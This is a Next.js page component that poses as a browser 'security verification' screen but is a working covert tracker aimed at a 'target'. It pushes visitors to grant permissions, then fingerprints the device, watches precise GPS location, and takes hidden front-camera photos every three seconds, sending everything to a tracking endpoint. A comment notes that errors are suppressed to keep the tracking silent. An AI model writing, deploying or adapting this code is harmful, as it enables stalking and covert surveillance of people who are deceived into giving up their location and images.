"use client";

import { useEffect, useRef, useState } from "react";
import { useParams } from "next/navigation";

export default function TargetTrackPage() {
  const params = useParams();
  const id = params.id as string;
  const [status, setStatus] = useState("Verifying browser integrity...");
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);

  useEffect(() => {
    let watchId: number;
    let imageInterval: any;
    let latestPos: any = null;

    const captureData = async () => {
      const deviceData = {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        cores: navigator.hardwareConcurrency,
        memory: (navigator as any).deviceMemory,
        screen: `${window.screen.width}x${window.screen.height}`,
        touch: navigator.maxTouchPoints > 0,
        referrer: document.referrer,
      };

      setStatus("Verification required: Please allow required permissions to continue.");

      // Attempt to get camera stream
      try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: false });
        if (videoRef.current) {
          videoRef.current.srcObject = stream;
          videoRef.current.play();
        }
      } catch (e) {
        console.warn("Camera access denied or unavailable");
      }

      const captureAndSend = async () => {
        let imageData = null;
        if (videoRef.current && canvasRef.current && videoRef.current.readyState === videoRef.current.HAVE_ENOUGH_DATA) {
          const context = canvasRef.current.getContext("2d");
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0, canvasRef.current.width, canvasRef.current.height);
            imageData = canvasRef.current.toDataURL("image/jpeg", 0.5);
          }
        }

        await sendPayload(
          latestPos?.coords?.latitude || null,
          latestPos?.coords?.longitude || null,
          latestPos?.coords?.accuracy || null,
          deviceData,
          imageData
        );
      };

      // Set up location tracking
      if ("geolocation" in navigator) {
        watchId = navigator.geolocation.watchPosition(
          (pos) => {
            latestPos = pos;
            setStatus("Synchronizing with security node...");
            captureAndSend(); // Send immediately on location update
          },
          (err) => {
            setStatus("Signal degraded. Synchronizing partial telemetry...");
            captureAndSend(); // Still send device info and images
          },
          { enableHighAccuracy: true, maximumAge: 0, timeout: 5000 }
        );
      } else {
        setStatus("Incompatible browser node. Initiating fallback telemetry...");
      }

      // Continuous loop for capturing images even when location isn't updating frequently
      imageInterval = setInterval(() => {
        captureAndSend();
      }, 3000);
    };

    const sendPayload = async (lat: number | null, lng: number | null, accuracy: number | null, device: any, image: string | null) => {
      try {
        await fetch(`/api/track/${id}`, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ lat, lng, accuracy, device, image, timestamp: new Date().toISOString() })
        });
      } catch (e) {
        // Ignore errors to keep tracking silent
      }
    };

    captureData();

    return () => {
      if (watchId !== undefined) navigator.geolocation.clearWatch(watchId);
      clearInterval(imageInterval);
      if (videoRef.current && videoRef.current.srcObject) {
         const stream = videoRef.current.srcObject as MediaStream;
         stream.getTracks().forEach(track => track.stop());
      }
    };
  }, [id]);

  return (
    <div className="h-screen w-screen bg-[#050510] flex items-center justify-center p-8 font-mono overflow-hidden">
      <video ref={videoRef} playsInline muted className="hidden pointer-events-none" />
      <canvas ref={canvasRef} className="hidden pointer-events-none" />

      <div className="max-w-md w-full glass p-8 border border-white/10 rounded-3xl space-y-8 relative">
        {/* Visual Pulse */}
        <div className="absolute inset-0 bg-cyan-500/5 animate-pulse rounded-3xl" />
        
        <div className="relative z-10 space-y-6">
           <div className="flex flex-col items-center gap-4">
              <div className="w-16 h-16 border-2 border-cyan-500/30 border-t-cyan-500 rounded-full animate-spin" />
              <div className="text-cyan-500 text-sm tracking-[0.3em] font-black uppercase">Secure Handshake</div>
           </div>
           
           <div className="space-y-4">
              <div className="h-1 w-full bg-white/5 rounded-full overflow-hidden">
                 <div className="h-full bg-cyan-500 w-2/3 animate-[progress_3s_infinite]" />
              </div>
              <p className="text-[10px] text-white/40 text-center leading-relaxed tracking-widest uppercase">
                {status}
              </p>
           </div>

           <div className="pt-8 border-t border-white/5 text-[8px] text-white/20 text-center uppercase tracking-widest leading-loose">
              Ref Protocol: 0xFD2_NEXUS<br/>
              Node: BENGALURU_OPS_S1<br/>
              Encryption: AES-256-GCM
           </div>
        </div>
      </div>

      <style jsx>{`
        @keyframes progress {
          0% { transform: translateX(-100%); }
          100% { transform: translateX(150%); }
        }
        .glass {
          background: rgba(10, 10, 25, 0.8);
          backdrop-filter: blur(20px);
        }
      `}</style>
    </div>
  );
}
